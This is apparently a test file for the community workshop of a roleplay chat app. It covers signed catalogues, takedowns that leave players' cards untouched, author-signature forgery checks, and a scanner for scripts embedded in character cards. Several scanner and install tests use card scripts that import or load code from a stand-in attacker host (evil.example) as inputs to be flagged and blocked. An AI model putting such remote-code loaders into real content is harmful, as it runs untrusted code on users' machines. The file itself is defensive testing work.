  assert.equal((await call('/api/workshop/installed')).body.items[0].status, 'latest')
})

test('下架: a common reason only marks what is installed; a malicious one also warns once. Nothing of the player\'s is removed', async t => {
  const server = await host(t, source([CARD('1.0.0'), BOOK]))
  const { ready, call, dataRoot } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })
  await call('/api/workshop/items/another.north/install', { method: 'POST', body: {} })
  const before = await readdir(path.join(dataRoot, 'cards'))
  const settingsBefore = (await call('/api/settings')).body
  server.files = source([], { serial: 2, revoked: [{ id: 'someone.yanhuiguan', reason: 'copied', note: '搬运' }, { id: 'another.north', reason: 'malicious', note: '会把对话发出去' }] })
  const catalog = (await call('/api/workshop/refresh', { method: 'POST' })).body
  assert.equal(catalog.items.length, 0, 'not offered any more')
  const installed = (await call('/api/workshop/installed')).body
  const card = installed.items.find(i => i.id === 'someone.yanhuiguan')
  assert.equal(card.status, 'revoked')
  assert.equal(card.revoked.reason, 'copied')
  assert.deepEqual(installed.warnings.map(w => w.id), ['another.north'])
  await call('/api/workshop/installed/another.north/seen', { method: 'POST' })
  assert.deepEqual((await call('/api/workshop/installed')).body.warnings, [], 'once')
  // Still there, still playable; settings untouched.
  assert.deepEqual(await readdir(path.join(dataRoot, 'cards')), before)
  assert.equal((await call('/api/worldbooks')).body.length, 1)
  assert.ok((await call('/api/chats', { method: 'POST', body: { cardId: card.localId } })).body.id)
  const settingsAfter = (await call('/api/settings')).body
  assert.deepEqual({ ...settingsAfter, updatedAt: undefined }, { ...settingsBefore, updatedAt: undefined })
})

test('the workshop code has no way to delete or change anything because a source said so', async () => {
  // Everything that removes or changes the player's things is reached from install, update, undo and remove,
  // each a request of the player's; reading a source (refresh, readSource, the 下架表) only keeps data.
  const code = await readFile(path.join(ROOT, 'server', 'workshop', 'index.mjs'), 'utf8')
  const reading = code.slice(code.indexOf('// ─── reading a source'), code.indexOf('// ─── what the page sees'))
  assert.doesNotMatch(reading, /local\.(remove|put)|saveSettings|updateSettings|deleteCard|deleteBook|rm\(/)
  assert.match(code, /A SOURCE NEVER DELETES OR CHANGES ANYTHING OF THE PLAYER'S/)
})

test('two addresses, one down: browsing and installing still work', async t => {
  const server = await host(t, source([CARD('1.0.0')]))
  const dead = await deadAddress()
  const { ready, call } = await tavern(t, [dead, server.base])
  const catalog = await ready()
  assert.equal(catalog.items.length, 1)
  assert.equal(catalog.sources[0].via, 'addr1')
  assert.equal((await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })).status, 200)
})

test('pictures come through the server, only the ones the source lists, and only pictures', async t => {
  const card = { ...CARD('1.0.0'), thumb: { name: 'yan.png', bytes: PNG } }
  const files = source([card])
  files.set('thumbs/other.png', PNG)
  files.set('thumbs/not.png', Buffer.from('<script>'))
  const server = await host(t, files)
  const { ready, base } = await tavern(t, [server.base])
  await ready()
  const picture = name => fetch(`${base}/api/workshop/picture?source=official&path=${encodeURIComponent(name)}`)
  const ok = await picture('thumbs/yan.png')
  assert.equal(ok.status, 200)
  assert.equal(ok.headers.get('content-type'), 'image/png')
  assert.equal((await picture('thumbs/other.png')).status, 404, 'not listed')
  assert.equal((await picture('../source.json')).status, 404)
  const hits = server.hits
  assert.equal((await picture('thumbs/yan.png')).status, 200)
  assert.equal(server.hits, hits, 'kept after the first time')
})

test('without a key (the official source until it exists) nothing connects', async t => {
  const server = await host(t, source([CARD('1.0.0')]))
  const { ready } = await tavern(t, [server.base], { keys: [] })
  const catalog = await ready()
  assert.equal(catalog.sources[0].closed, true)
  assert.equal(server.hits, 0)
})

test('a preset and a 文风 from the workshop land in their own lists; a 文风 the player has already is only recorded', async t => {
  const preset = { meta: { id: 'another.plain', type: 'preset', name: '简洁预设', version: '1.0.0', rating: 'all', fileName: 'another.plain-1.0.0.json' }, bytes: Buffer.from(JSON.stringify({ name: '简洁预设', prompts: [{ identifier: 'main', name: '主提示', role: 'system', content: '你是叙述者。' }], prompt_order: [{ character_id: 100001, order: [{ identifier: 'main', enabled: true }] }] })) }
  const style = { meta: { id: 'another.ink', type: 'style', name: '水墨笔调', version: '1.0.0', rating: 'all', fileName: 'another.ink-1.0.0.json' }, bytes: Buffer.from(JSON.stringify({ name: '水墨笔调', content: '用短句。' })) }
  const server = await host(t, source([preset, style]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  assert.equal((await call('/api/workshop/items/another.plain/install', { method: 'POST', body: {} })).status, 200)
  assert.deepEqual((await call('/api/presets')).body.map(p => p.name), ['简洁预设'])
  // The same style added by hand first: installing records it, and removing from 已安装 leaves it.
  await call('/api/styles/import', { method: 'POST', body: { text: JSON.stringify({ name: '水墨笔调', content: '用短句。' }), filename: 'a.json' } })
  const done = (await call('/api/workshop/items/another.ink/install', { method: 'POST', body: {} })).body
  assert.equal(done.installed[0].adopted, true)
  await call('/api/workshop/installed/another.ink', { method: 'DELETE', body: {} })
  assert.ok((await call('/api/styles')).body.items.some(item => item.name === '水墨笔调'))
  assert.equal((await call('/api/workshop/installed')).body.items.length, 1)
})

test('at start: read again only with something installed, the switch on and a day gone by; otherwise from the cache, no connection', async t => {
  const server = await host(t, source([CARD('1.0.0')]))
  const { app, ready, call } = await tavern(t, [server.base])
  // Before the player agreed: nothing.
  assert.equal((await call('/api/workshop/start', { method: 'POST' })).body.items.length, 0)
  assert.equal(server.hits, 0)
  await ready()
  await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })
  // Read less than a day ago: the cache only.
  let hits = server.hits
  await call('/api/workshop/start', { method: 'POST' })
  assert.equal(server.hits, hits)
  // A day later, switch off: still nothing; switch on: it reads, and a takedown shows.
  const prefsFile = path.join(app.store.dirs.root, 'workshop', 'sources.json')
  const prefs = JSON.parse(await readFile(prefsFile, 'utf8'))
  prefs.sources.official.checkedAt = Date.now() - 2 * 24 * 3600 * 1000
  const { writeFile } = await import('node:fs/promises')
  await writeFile(prefsFile, JSON.stringify(prefs))
  server.files = source([], { serial: 2, revoked: [{ id: 'someone.yanhuiguan', reason: 'malicious', note: 'x' }] })
  assert.equal((await call('/api/workshop/settings', { method: 'PUT', body: { checkAtStart: false } })).body.checkAtStart, false)
  hits = server.hits
  await call('/api/workshop/start', { method: 'POST' })
  assert.equal(server.hits, hits, 'switched off')
  await call('/api/workshop/settings', { method: 'PUT', body: { checkAtStart: true } })
  // A new run of the app reads once at start (this one already did).
  const second = createApp({ dataRoot: app.store.dirs.root, proxy: 'off', edition: 'release', workshop: { sources: [{ ...OFFICIAL, keys: [KEYS.publicKey], addresses: [{ name: 'a', base: server.base }] }] } })
  const listening = await second.listen({ port: 0 })
  t.after(() => {
    second.network.stop()
    listening.closeAllConnections?.()
    listening.close()
  })
  const res = await fetch(`http://127.0.0.1:${listening.address().port}/api/workshop/start`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-agent-tavern': '1' } })
  const started = await res.json()
  assert.ok(server.hits > hits)
  assert.deepEqual(started.warnings.map(w => w.id), ['someone.yanhuiguan'])
})

test('the cache keeps the installed versions\' files and the shards the header names, and lets the rest go', async t => {
  const v1 = CARD('1.0.0')
  const server = await host(t, source([v1, BOOK]))
  const { app, ready, call } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/someone.yanhuiguan/install', { method: 'POST', body: {} })
  await call('/api/workshop/items/another.north/install', { method: 'POST', body: {} })
  const cache = folder => readdir(path.join(app.store.dirs.root, 'workshop', 'cache', 'official', folder)).catch(() => [])
  assert.equal((await cache('files')).length, 2)
  const v2 = CARD('1.1.0')
  const v3 = CARD('1.2.0')
  server.files = source([v2, BOOK], { serial: 2 })
  await call('/api/workshop/refresh', { method: 'POST' })
  await call('/api/workshop/items/someone.yanhuiguan/update', { method: 'POST', body: {} })
  server.files = source([v3, BOOK], { serial: 3 })
  await call('/api/workshop/refresh', { method: 'POST' })
  await call('/api/workshop/items/someone.yanhuiguan/update', { method: 'POST', body: {} })
  // 1.2.0, 1.1.0 and 1.0.0 of the card (three versions) and the book.
  assert.equal((await cache('files')).length, 4)
  await call('/api/workshop/installed/another.north', { method: 'DELETE', body: {} })
  assert.equal((await cache('files')).length, 3)
  // Two shards (cards, packs) of the current header only.
  assert.equal((await cache('shards')).length, 2)
  assert.equal((await cache('revoked')).length, 1)
})

test('authors.json: an item must be its author\'s, and an author signature must hold; the name shown is the author table\'s', async t => {
  const someone = newKeyPair()
  const other = newKeyPair()
  const authors = { someone: { name: '某作者（表里）', publicKey: someone.publicKey, privateKeyPem: someone.privateKeyPem }, another: { name: '另一位', publicKey: other.publicKey } }
  const files = source([CARD('1.0.0'), BOOK], { authors })
  const server = await host(t, files)
  const { ready, call } = await tavern(t, [server.base])
  const items = (await ready()).items
  const card = items.find(i => i.id === 'someone.yanhuiguan')
  assert.equal(card.author.name, '某作者（表里）')
  assert.equal(card.authorSigned, true)
  assert.ok(items.find(i => i.id === 'another.north'), 'listed in the table, not signed: kept')

  // Claiming another author's key, or a signature that is not the author's: dropped.
  const shard = JSON.parse(files.get('shards/cards-0001.json'))
  shard[0].author.key = keyPrint(other.publicKey)
  const packs = JSON.parse(files.get('shards/packs-0001.json'))
  packs[0].authorSig = shard[0].authorSig
  const forged = new Map(files)
  const { createHash } = await import('node:crypto')
  const header = JSON.parse(files.get('source.json'))
  for (const [name, list, at] of [['shards/cards-0001.json', shard, 0], ['shards/packs-0001.json', packs, 1]]) {
    const bytes = Buffer.from(JSON.stringify(list))
    forged.set(name, bytes)
    header.shards[at].sha256 = createHash('sha256').update(bytes).digest('hex')
  }
  header.serial = 2
  const headerBytes = Buffer.from(JSON.stringify(header))
  forged.set('source.json', headerBytes)
  forged.set('source.json.sig', Buffer.from(signHeader(headerBytes, KEYS.privateKeyPem)))
  server.files = forged
  const after = (await call('/api/workshop/refresh', { method: 'POST' })).body
  assert.equal(after.sources[0].serial, 2)
  assert.deepEqual(after.items, [])
  assert.equal(after.sources[0].dropped, 2)
})

test('a card imported by hand that is, unchanged, a version the workshop reviewed is told so; once changed here, not', async t => {
  const card = CARD('1.0.0')
  const server = await host(t, source([card]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  const imported = (await call('/api/cards/import', { method: 'POST', body: { filename: 'x.png', data: card.bytes.toString('base64') } })).body
  const same = (await call('/api/workshop/installed')).body.same
  assert.deepEqual(same, [{ cardId: imported.id, id: 'someone.yanhuiguan', name: '雁回关', version: '1.0.0' }])
  await call(`/api/cards/${imported.id}/edit`, { method: 'PUT', body: { description: '改过了' } })
  assert.deepEqual((await call('/api/workshop/installed')).body.same, [])
  // Another file: not the same.
  const other = (await call('/api/cards/import', { method: 'POST', body: { filename: 'y.png', data: cardPng('别的卡').toString('base64') } })).body
  assert.ok(!(await call('/api/workshop/installed')).body.same.some(match => match.cardId === other.id))
})

// ─── M2: cards with code ────────────────────────────────────────────────

const scriptedCard = (version, code, { read = true, extra = {} } = {}) => ({
  meta: { id: 'someone.machine-city', type: 'card', name: '机关城', version, rating: 'all', scripts: { read }, fileName: `someone.machine-city-${version}.png` },
  bytes: cardPng('机关城', { extensions: { tavern_helper: { scripts: [{ name: '状态栏', content: code, enabled: true }] } }, ...extra }),
})

test('the code of a card is read for what it can do: abilities, hosts, remote code, the same print for the same code', async () => {
  const { scanCard, unionScripts } = await import('../server/workshop/scan.mjs')
  const { addedBy, upgradeDiff } = await import('../web/shared/abilities.js')
  const raw = code => ({ data: { name: 'x', first_mes: '你好', extensions: { tavern_helper: { scripts: [{ name: 'a', content: code }] } } } })
  assert.equal(scanCard({ data: { name: 'x', first_mes: '你好', extensions: {} } }), null)
  const one = scanCard(raw(`const v = getVariables(); await generate({ user_input: 'x' }); fetch('https://api.example.com/v1')`))
  assert.deepEqual(one.uses, ['vars', 'model', 'net'])
  assert.deepEqual(one.hosts, ['api.example.com'])
  assert.equal(one.remote, false)
  assert.equal(scanCard(raw(`import 'https://evil.example/x.js'`)).remote, true)
  assert.equal(scanCard(raw(`import 'https://testingcf.jsdelivr.net/gh/MagicalAstrogy/MagVarUpdate/artifact/bundle.js'`)).remote, false, 'MVU is built in')
  assert.equal(scanCard(raw(`$('body').load('https://evil.example/page')`)).remote, true)
  assert.equal(scanCard(raw('a')).sha256, scanCard(raw('a')).sha256)
  assert.notEqual(scanCard(raw('a')).sha256, scanCard(raw('b')).sha256)
  // An HTML opening is code too; a plain one is not.
  assert.equal(scanCard({ data: { name: 'x', first_mes: '<div onclick="x()">状态</div>', extensions: {} } }).count, 1)
  // The union of what a source lists and what the app finds; what a new version adds.
  const union = unionScripts({ uses: ['send'], hosts: ['a.com'], read: true, why: { send: '自动推进' } }, one)
  assert.deepEqual(union.uses, ['vars', 'send', 'model', 'net'])
  assert.deepEqual(union.hosts, ['a.com', 'api.example.com'])
  assert.equal(union.read, true)
  assert.deepEqual(addedBy(upgradeDiff({ uses: ['vars'], hosts: [] }, one)), { uses: ['model', 'net'], hosts: ['api.example.com'], code: false })
  assert.deepEqual(addedBy(upgradeDiff(one, one)), { uses: [], hosts: [], code: false })
})

test('a read card with code installs: its hosts kept for its frames, scripts on; remote code is not installed', async t => {
  const card = scriptedCard('1.0.0', `getVariables(); fetch('https://img.example.com/a.png')`)
  const remote = { ...scriptedCard('1.0.0', `import 'https://evil.example/run.js'`), meta: { ...scriptedCard('1.0.0', '').meta, id: 'someone.remote', fileName: 'someone.remote-1.0.0.png' } }
  const server = await host(t, source([card, remote]))
  const { ready, call } = await tavern(t, [server.base])
  const items = (await ready()).items
  assert.equal(items.find(i => i.id === 'someone.remote').blocks[0].code, 'remote')
  assert.equal(items.find(i => i.id === 'someone.machine-city').installable, true)
  const done = await call('/api/workshop/items/someone.machine-city/install', { method: 'POST', body: {} })
  assert.equal(done.status, 200)
  const [installed] = (await call('/api/cards')).body
  assert.deepEqual(installed.workshopHosts, ['img.example.com'])
  assert.equal(installed.scriptsOff, false)
  assert.equal((await call('/api/workshop/items/someone.remote/install', { method: 'POST', body: {} })).status, 400)
  // A card imported by hand: no limit (workshopHosts null), scripts on as before.
  const own = (await call('/api/cards/import', { method: 'POST', body: { filename: 'own.png', data: cardPng('自己的', { extensions: { tavern_helper: { scripts: [{ name: 'a', content: 'fetch("https://x.com")' }] } } }).toString('base64') } })).body
  const ownSummary = (await call('/api/cards')).body.find(c => c.id === own.id)
  assert.equal(ownSummary.workshopHosts, null)
  assert.equal(ownSummary.scriptsOff, false)
})

test('an update whose code can do more asks first; without a yes it stays, with one what the player answered before stays', async t => {
  const v1 = scriptedCard('1.0.0', 'getVariables()')
  const v2 = scriptedCard('1.1.0', `getVariables(); await generate({ user_input: 'x' }); fetch('https://new.example.com')`)
  const server = await host(t, source([v1]))
  const { app, ready, call } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/someone.machine-city/install', { method: 'POST', body: {} })
  const [card] = (await call('/api/cards')).body
  await call(`/api/cards/${card.id}/script-permissions`, { method: 'PUT', body: { model: true } })
  server.files = source([v2], { serial: 2 })
  await call('/api/workshop/refresh', { method: 'POST' })
  const asked = await call('/api/workshop/items/someone.machine-city/update', { method: 'POST', body: {} })
  assert.equal(asked.status, 409)
  assert.equal(asked.body.needsConfirm, true)
  assert.deepEqual(asked.body.more, { uses: ['model', 'net'], hosts: ['new.example.com'], code: false })
  assert.equal((await call('/api/workshop/installed')).body.items[0].version, '1.0.0', 'stays without a yes')
  const done = await call('/api/workshop/items/someone.machine-city/update', { method: 'POST', body: { confirmMore: true } })
  assert.equal(done.body.installed.version, '1.1.0')
  const after = (await call('/api/cards')).body.find(c => c.id === card.id)
  assert.equal(after.grantsEpoch, 0, 'no browser forgets its answers')
  assert.deepEqual(after.workshopHosts, ['new.example.com'])
  assert.equal((await call(`/api/cards/${card.id}/script-permissions`)).body.model, true)
  void app
})

test('the scripts switch: off stops the card\'s scripts; a malicious 下架 turns it off once, and on again needs a knowing yes; nothing is deleted', async t => {
  const card = scriptedCard('1.0.0', 'getVariables(); replaceScriptButtons([{ name: "推进", visible: true }]); $("body").text("x")')
  const server = await host(t, source([card]))
  const { ready, call } = await tavern(t, [server.base])
  await ready()
  await call('/api/workshop/items/someone.machine-city/install', { method: 'POST', body: {} })
  const [installed] = (await call('/api/cards')).body
  const chat = (await call('/api/chats', { method: 'POST', body: { cardId: installed.id } })).body
  // Off by hand: the page gets no scripts for it.
  assert.equal((await call(`/api/cards/${installed.id}/scripts`, { method: 'PUT', body: { on: false } })).body.scriptsOff, true)
  assert.deepEqual((await call(`/api/cards/${installed.id}/script-buttons`)).body, { page: [], server: [] })
  await call(`/api/cards/${installed.id}/scripts`, { method: 'PUT', body: { on: true } })
  // Marked malicious: off and locked, once.
  server.files = source([], { serial: 2, revoked: [{ id: 'someone.machine-city', reason: 'malicious', note: '会把对话发出去' }] })
  await call('/api/workshop/refresh', { method: 'POST' })
  let now = (await call('/api/cards')).body.find(c => c.id === installed.id)
  assert.equal(now.scriptsOff, true)
  assert.equal(now.scriptsLock, 'malicious')
  assert.equal((await call(`/api/cards/${installed.id}/scripts`, { method: 'PUT', body: { on: true } })).status, 409)
  assert.equal((await call(`/api/cards/${installed.id}/scripts`, { method: 'PUT', body: { on: true, confirm: true } })).body.scriptsOff, false)
  // Not turned off again by the same 下架 (the player's yes stands); the card and its chat are all there.
  await call('/api/workshop/refresh', { method: 'POST' })
  now = (await call('/api/cards')).body.find(c => c.id === installed.id)
  assert.equal(now.scriptsOff, false)
  assert.ok((await call(`/api/chats/${chat.id}`)).body.id)
})

test('a card frame\'s policy: none for a card imported by hand or a preset\'s frame; only the height report when off; declared hosts from the workshop', async () => {
  const { framePolicy } = await import('../web/render.js')
  const origin = 'http://127.0.0.1:8790'
  assert.equal(framePolicy({ cardId: 'a', hosts: null }, 'n', origin), null)
  assert.equal(framePolicy({ cardId: 'a', owner: 'preset:x', scriptsOff: true, hosts: [] }, 'n', origin), null)
  const off = framePolicy({ cardId: 'a', scriptsOff: true }, 'N1', origin)
  // Off: nothing runs at all now, not even the app's own height report (第四次复核: measured from outside).
  assert.match(off, /script-src 'none';/)
  assert.match(off, /connect-src 'none'/)
  const workshop = framePolicy({ cardId: 'a', hosts: ['img.example.com', 'bad host;'] }, 'n', origin)
  assert.match(workshop, /connect-src data: blob: http:\/\/127\.0\.0\.1:8790 https:\/\/img\.example\.com http:\/\/img\.example\.com wss:\/\/img\.example\.com https:\/\/testingcf\.jsdelivr\.net/)
  assert.doesNotMatch(workshop, /bad host/)
  assert.doesNotMatch(workshop, /connect-src[^;]*\*/)
})
